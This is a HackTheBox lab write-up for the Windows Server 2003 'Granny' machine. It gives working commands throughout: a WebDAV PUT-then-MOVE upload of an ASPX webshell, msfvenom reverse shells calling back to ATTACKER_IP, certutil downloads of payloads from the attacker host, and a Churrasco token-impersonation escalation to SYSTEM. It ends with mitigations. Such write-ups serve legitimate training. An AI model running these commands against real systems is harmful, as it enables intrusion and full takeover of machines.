# Granny — HackTheBox Machine Writeup

## 📌 Overview
- Platform: HackTheBox
- Target: Granny
- OS: Windows
- Difficulty: Easy

---

## 🔍 Enumeration

### Initial Port Scan

```bash
nmap -T4 -sV -Pn -n -sC <TARGET_IP> -v
```

The scan revealed one open port:

```
80/tcp — Microsoft IIS httpd 6.0
```

The nmap default scripts automatically ran the WebDAV scan and revealed critical information:

```
http-webdav-scan:
  Allowed Methods: OPTIONS, TRACE, GET, HEAD, DELETE, COPY, MOVE,
                   PROPFIND, PROPPATCH, SEARCH, MKCOL, LOCK, UNLOCK
  Public Options:  OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST,
                   COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
```

The presence of `PUT`, `MOVE`, and `COPY` methods confirmed WebDAV was enabled.

**Key observations from nmap:**
- IIS 6.0 is an old version associated with Windows Server 2003
- `X-Powered-By: ASP.NET` header confirmed ASPX files would execute if uploaded
- WebDAV methods like PUT and MOVE indicated potential file upload capability

---

## 🌐 Web Enumeration

### Initial Website Inspection

Browsing port 80 showed a default IIS "Under Construction" page with no visible content.

### HTTP Method Enumeration

```bash
curl -v -X OPTIONS http://<TARGET_IP>/
```

Confirmed WebDAV methods including PUT and MOVE in the `Allow` header.

### WebDAV Testing

```bash
davtest -url http://<TARGET_IP>/
```

Results showed direct ASPX upload was blocked but txt and other extensions were permitted, confirming the txt-then-MOVE technique would be required.

---

## ⚔️ Exploitation — WebDAV File Upload

### Understanding the Attack

IIS 6.0 with WebDAV enabled allows file uploads via the HTTP PUT method. However, executable extensions like `.aspx` are blocked on direct upload. The bypass: upload the webshell as `.txt`, then rename it to `.aspx` using the HTTP MOVE method. IIS does not re-check the extension during a MOVE operation.

### Step 1 — Prepare the Webshell

```bash
cp /usr/share/webshells/aspx/cmdasp.aspx .
```

### Step 2 — Upload as .txt

```bash
curl -X PUT http://<TARGET_IP>/shell.txt --data-binary @cmdasp.aspx
```

The `--data-binary` flag is critical here. Using `-d` instead corrupts the file by altering line endings and special characters.

### Step 3 — Rename to .aspx Using MOVE

```bash
curl -X MOVE http://<TARGET_IP>/shell.txt -H 'Destination:http://<TARGET_IP>/shell.aspx'
```

### Step 4 — Trigger the Webshell

Browsing to:
```
http://<TARGET_IP>/shell.aspx
```

Displayed a command execution form confirming RCE as `NT AUTHORITY\NETWORK SERVICE`.

### Step 5 — Upgrade to Reverse Shell

Generated a reverse shell payload:

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f aspx -o rev.aspx
```

Uploaded and moved the same way:

```bash
curl -X PUT http://<TARGET_IP>/rev.txt --data-binary @rev.aspx
curl -X MOVE http://<TARGET_IP>/rev.txt -H 'Destination:http://<TARGET_IP>/rev.aspx'
```

Started listener and triggered:

```bash
nc -lvnp 4444
curl http://<TARGET_IP>/rev.aspx
```

Shell landed as `nt authority\network service`.

---

## 🔎 Post-Exploitation Enumeration

### Token Privilege Check

```
whoami /priv
```

Key finding:

```
SeImpersonatePrivilege    Impersonate a client after authentication    Enabled
```

`SeImpersonatePrivilege` being enabled is the fast path to SYSTEM on service accounts.

### System Information

```
systeminfo
```

Key findings:
- OS: Windows Server 2003 Standard Edition SP2
- Architecture: x86-based PC
- Hotfix(s): 1 Hotfix installed (essentially unpatched)

---

## 🚀 Privilege Escalation

### Why SeImpersonatePrivilege Matters

Service accounts like `NETWORK SERVICE` receive `SeImpersonatePrivilege` by design so they can act on behalf of connecting users. This privilege allows the account to impersonate any authentication token presented to it.

The exploit: create a fake local server and trick a SYSTEM-level Windows service into authenticating to it. When SYSTEM connects, capture and impersonate that token, then create a new process running as SYSTEM.

### Choosing the Right Tool

Different Windows versions require different potato-family tools:

| Tool | Target OS |
|------|-----------|
| Churrasco | Windows XP / Server 2003 |
| Juicy Potato | Windows Vista → Server 2016 |
| PrintSpoofer / GodPotato | Windows 10 / Server 2019+ |

Since the target is Server 2003, **Churrasco** is the correct tool.

### Transferring Tools

On Kali, start an HTTP server in the directory containing the binaries:

```bash
python3 -m http.server 80
```

On the target, download using certutil without the `-split` flag (required on Server 2003):

```
certutil -urlcache -f "http://<ATTACKER_IP>/churrasco.exe" "C:\Windows\Temp\churrasco.exe"
certutil -urlcache -f "http://<ATTACKER_IP>/shell.exe" "C:\Windows\Temp\shell.exe"
```

Generate the SYSTEM callback payload:

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=5555 -f exe -o shell.exe
```

### Executing the Exploit

Start a second listener:

```bash
nc -lvnp 5555
```

Run Churrasco pointing at the reverse shell:

```
C:\Windows\Temp\churrasco.exe "C:\Windows\Temp\shell.exe"
```

Shell landed as `nt authority\system`.

---

## 🎯 Flags

Note: Windows Server 2003 uses `Documents and Settings` instead of `Users` for the profile path. This changed to `Users` from Vista onwards.

```
type "C:\Documents and Settings\Lakis\Desktop\user.txt"
type "C:\Documents and Settings\Administrator\Desktop\root.txt"
```

---

## 🧠 Lessons Learned

| Finding | Impact | Mitigation |
|---------|--------|------------|
| WebDAV enabled on IIS 6.0 | File upload to webroot → RCE | Disable WebDAV if not needed |
| ASPX execution via MOVE bypass | Filter bypass → code execution | Restrict MOVE operations on executable paths |
| NETWORK SERVICE with SeImpersonatePrivilege | Token theft → SYSTEM | Run services as dedicated low-privilege accounts without this privilege |
| Unpatched Server 2003 | Multiple kernel and local exploits available | Patch or decommission end-of-life systems |

---

## 🔑 Key Concepts

**WebDAV PUT/MOVE bypass:** Direct ASPX uploads are blocked but MOVE renames are not extension-checked. Upload as txt, rename to aspx. Always use `--data-binary` not `-d` when uploading files with curl to preserve exact byte content.

**SeImpersonatePrivilege = fast path to SYSTEM:** When a service account has this privilege, token impersonation via a potato exploit almost always works. Check it first with `whoami /priv` before any other privesc research.

**OS-appropriate potato tool:** Always match the exploit to the OS version. Churrasco for Server 2003, Juicy Potato for Vista through 2016, PrintSpoofer/GodPotato for modern Windows.

**Documents and Settings vs Users:** Server 2003 and XP store profiles at `C:\Documents and Settings\`. Vista and later use `C:\Users\`. Adjust flag paths accordingly.

---

## 🛠️ Tools Used

- `nmap` — port scan and WebDAV discovery
- `curl` — HTTP method testing and WebDAV file upload
- `davtest` — WebDAV writability testing
- `msfvenom` — reverse shell payload generation
- `netcat` — reverse shell listener
- `churrasco` — token impersonation exploit for Server 2003
